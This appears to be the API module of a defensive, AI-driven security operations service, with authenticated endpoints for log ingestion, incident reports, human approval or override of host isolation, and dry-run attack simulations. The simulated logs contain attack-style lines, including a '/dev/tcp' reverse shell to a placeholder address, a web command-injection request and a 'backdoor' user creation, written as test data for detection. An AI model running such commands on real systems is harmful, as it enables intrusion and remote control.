import hmac
import json
import time
from fastapi import BackgroundTasks, Depends, FastAPI, Header, HTTPException
from fastapi.responses import JSONResponse, PlainTextResponse
from . import agent, config, engine, parser, responder, store
from .models import RawBatch


def auth_admin(x_api_key: str = Header("")):
    if not hmac.compare_digest(x_api_key, config.API_KEY):
        raise HTTPException(401, "Invalid admin API key")


def auth_ingest(x_api_key: str = Header("")):
    if not (hmac.compare_digest(x_api_key, config.INGEST_KEY) or hmac.compare_digest(x_api_key, config.API_KEY)):
        raise HTTPException(401, "Invalid ingest API key")


app = FastAPI(title="Agentic AI SOC")


def find(ip):
    if inc := store.get(ip):
        return inc
    raise HTTPException(404, "Not found")


@app.post("/ingest", dependencies=[Depends(auth_ingest)])
def ingest(batch: RawBatch, bg: BackgroundTasks):
    if batch.host not in config.HOSTS:
        raise HTTPException(400, "Unknown host")
    events = [e for line in batch.lines if (e := parser.parse(batch.host, batch.source, line))]
    if events:
        store.add_events(events)
        bg.add_task(engine.process)
    return {"parsed": len(events)}


@app.get("/status", dependencies=[Depends(auth_admin)])
def status():
    return {
        "dry_run": config.DRY_RUN,
        "model": config.MODEL,
        "queue": engine.jobs.qsize(),
        "hosts": config.HOSTS,
        "criticality": config.ASSET_CRITICALITY,
        "whitelist": sorted(config.WHITELIST),
        "ttl": config.BLOCK_TTL,
        "threshold": config.THRESHOLD,
    }


@app.put("/whitelist/{ip}", dependencies=[Depends(auth_admin)])
def allow(ip: str, remove: bool = False):
    if not parser.valid_ip(ip) or (remove and ip == config.SOC_IP):
        raise HTTPException(400, "Invalid or protected IP")
    (config.WHITELIST.discard if remove else config.WHITELIST.add)(ip)
    with open(config.WL_FILE, "w") as f:
        json.dump(sorted(config.WHITELIST), f)
    store.add_audit("admin", "whitelist_remove" if remove else "whitelist_add", ip)
    return sorted(config.WHITELIST)


@app.get("/events", dependencies=[Depends(auth_admin)])
def events():
    return store.recent()


@app.get("/incidents", dependencies=[Depends(auth_admin)])
def incidents():
    return store.incidents()


@app.get("/audit", dependencies=[Depends(auth_admin)])
def audit():
    return store.audit_logs()


@app.get("/incidents/{ip}/iocs", dependencies=[Depends(auth_admin)])
def iocs(ip: str):
    return find(ip).get("iocs", {})


@app.get("/incidents/{ip}/report", dependencies=[Depends(auth_admin)])
def report(ip: str, fmt: str = "md"):
    inc = find(ip)
    if fmt == "json":
        return JSONResponse(agent.report_json(inc))
    return PlainTextResponse(agent.report(inc))


@app.post("/incidents/{ip}/approve", dependencies=[Depends(auth_admin)])
def approve(ip: str):
    inc = engine.approve_pending(ip)
    if not inc:
        raise HTTPException(404, "Not found")
    store.add_audit("admin", "approve_isolate", ip, f"status={inc['status']}")
    return {"status": inc["status"], "actions": inc["actions"]}


@app.post("/incidents/{ip}/reject", dependencies=[Depends(auth_admin)])
def reject(ip: str):
    inc = engine.reject_pending(ip)
    if not inc:
        raise HTTPException(404, "Not found")
    store.add_audit("admin", "reject_isolate", ip, f"status={inc['status']}")
    return {"status": inc["status"]}


@app.post("/incidents/{ip}/override", dependencies=[Depends(auth_admin)])
def override(ip: str):
    with engine.lock:
        inc = find(ip)
        failed = [
            a["cmd"]
            for a in inc["actions"]
            if a["ok"]
            and not a.get("expired")
            and a["cmd"][1] in responder.UNDO
            and not responder.run(a["cmd"][0], responder.UNDO[a["cmd"][1]], a["cmd"][2])
        ]
        inc["pending_approvals"] = []
        inc["status"] = "override_failed" if failed else "overridden"
        store.save(inc)
        store.add_audit("admin", "override", ip, f"status={inc['status']}")
        return {"status": inc["status"], "failed": failed}


@app.post("/simulate/{scenario}", dependencies=[Depends(auth_admin)])
def simulate(scenario: str, bg: BackgroundTasks):
    if not config.DRY_RUN:
        raise HTTPException(409, "Simulation requires DRY_RUN=1")
    h1 = next(iter(config.HOSTS))
    h2 = list(config.HOSTS)[1] if len(config.HOSTS) > 1 else h1
    h1_ip = config.HOSTS[h1]
    batches = []
    if scenario == "apt_killchain":
        att = "192.168.56.100"
        c2 = "203.0.113.55"
        ssh = lambda r, ip: f"host sshd[1]: {r} password for alice from {ip} port 5000 ssh2"
        batches = [
            (h1, "suricata", [json.dumps({"event_type": "alert", "src_ip": att, "alert": {"signature": "ET SCAN Nmap"}})]),
            (h1, "auth", [ssh("Failed", att)] * 6),
            (h1, "auth", [ssh("Accepted", att)]),
            (h1, "auth", [
                "host sudo: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash",
                "host useradd[2]: new user: name=backdoor, UID=1002",
            ]),
            (h1, "audit", [f'type=SYSCALL msg=audit({time.time() + 1:.3f}:1): success=yes AUID="alice" key="sensitive" name="/srv/secret/keys.pem"']),
            (h2, "auth", [ssh("Accepted", h1_ip)]),
            (h1, "suricata", [json.dumps({"event_type": "flow", "src_ip": h1_ip, "dest_ip": c2, "flow": {"bytes_toserver": 5000000}})]),
        ]
    elif scenario == "stolen_key_exfil":
        att = "198.51.100.77"
        c2 = "203.0.113.99"
        batches = [
            (h1, "auth", [f"host sshd[1]: Accepted publickey for bob from {att} port 5100 ssh2"]),
            (h1, "audit", [f'type=SYSCALL msg=audit({time.time() + 1:.3f}:2): success=yes AUID="bob" key="sensitive" name="/srv/secret/db.sql"']),
            (h1, "suricata", [json.dumps({"event_type": "flow", "src_ip": h1_ip, "dest_ip": c2, "flow": {"bytes_toserver": 8500000}})]),
        ]
    elif scenario == "web_rce_persist":
        att = "203.0.113.200"
        batches = [
            (h1, "web", [f'{att} - - [15/Dec/2026:10:00:00 +0000] "GET /index.php?cmd=/bin/bash HTTP/1.1" 200']),
            (h1, "audit", [
                f'type=EXECVE msg=audit({time.time() + 1:.3f}:3): argc=3 a0="bash" a1="-i" "/dev/tcp/203.0.113.200/4444"',
                f'type=SYSCALL msg=audit({time.time() + 2:.3f}:4): success=yes AUID="www-data" key="persistence" name="/home/alice/.ssh/authorized_keys"',
            ]),
        ]
    elif scenario == "false_positive_admin":
        att = "192.168.56.50"
        ssh = lambda r: f"host sshd[1]: {r} password for admin_ops from {att} port 5200 ssh2"
        batches = [(h1, "auth", [ssh("Failed"), ssh("Failed"), ssh("Accepted")])]
    else:
        raise HTTPException(400, "Unknown scenario")

    total = 0
    for host, src, lines in batches:
        ev = [e for line in lines if (e := parser.parse(host, src, line))]
        if ev:
            store.add_events(ev)
            total += len(ev)
    if total:
        bg.add_task(engine.process)
    store.add_audit("admin", "simulate", scenario, f"parsed={total}")
    return {"scenario": scenario, "parsed": total}


@app.post("/reset", dependencies=[Depends(auth_admin)])
def reset():
    if not config.DRY_RUN:
        raise HTTPException(409, "Reset needs DRY_RUN=1")
    with engine.lock, store.db() as c:
        c.execute("DELETE FROM events")
        c.execute("DELETE FROM incidents")
    store.add_audit("admin", "reset", "all")
    return {"ok": True}
